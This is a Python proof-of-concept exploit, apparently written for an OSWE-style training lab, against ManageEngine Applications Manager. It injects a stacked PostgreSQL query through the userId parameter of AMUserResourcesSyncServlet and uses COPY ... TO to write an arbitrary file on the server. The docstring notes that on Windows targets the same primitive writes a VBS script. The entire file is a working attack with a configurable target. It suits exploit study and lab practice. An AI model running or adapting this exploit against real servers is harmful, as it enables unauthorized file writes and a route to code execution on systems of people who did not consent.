#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Demonstrate file write through PostgreSQL COPY TO using only the SQLi.

The app runs as a PostgreSQL superuser, so COPY ... TO is permitted. This is
the file-write primitive behind the "Accessing the File System" lesson.
On the original Windows target, COPY could write a VBS script under the
Applications Manager scripts directory; this Linux lab (genuine 12.9) writes
a proof file in the web/DB container.
"""

import argparse

import httpx


ENDPOINT = "/servlet/AMUserResourcesSyncServlet"


def main():
    parser = argparse.ArgumentParser(description="ManageEngine COPY TO file write")
    parser.add_argument("-t", "--target", default="https://127.0.0.1:8443")
    parser.add_argument("--file", default="/tmp/me_copy_proof.txt",
                        help="File path inside the db container")
    parser.add_argument("--content", default="COPY TO works from SQL injection",
                        help="Text to write (must not contain $$)")
    parser.add_argument("--proxy")
    args = parser.parse_args()

    if "$$" in args.content or "$$" in args.file:
        parser.error("content/file must not contain $$ in this simple PoC")

    sql = "COPY (SELECT $$%s$$) TO $$%s$$;" % (args.content, args.file)
    payload = "1;%s--" % sql
    url = args.target.rstrip("/") + ENDPOINT
    params = {"ForMasRange": "1", "userId": payload}

    with httpx.Client(verify=False, timeout=20, proxy=args.proxy) as client:
        response = client.get(url, params=params)

    print(f"[*] GET {url}")
    print(f"[*] SQL: {sql}")
    print(f"[*] HTTP {response.status_code}; body={response.text!r}")
    print(f"[+] If no SQL error was hidden, file {args.file} was written.")
    print(f"[i] Verify: docker exec oswe-manageengine cat {args.file}")


if __name__ == "__main__":
    main()
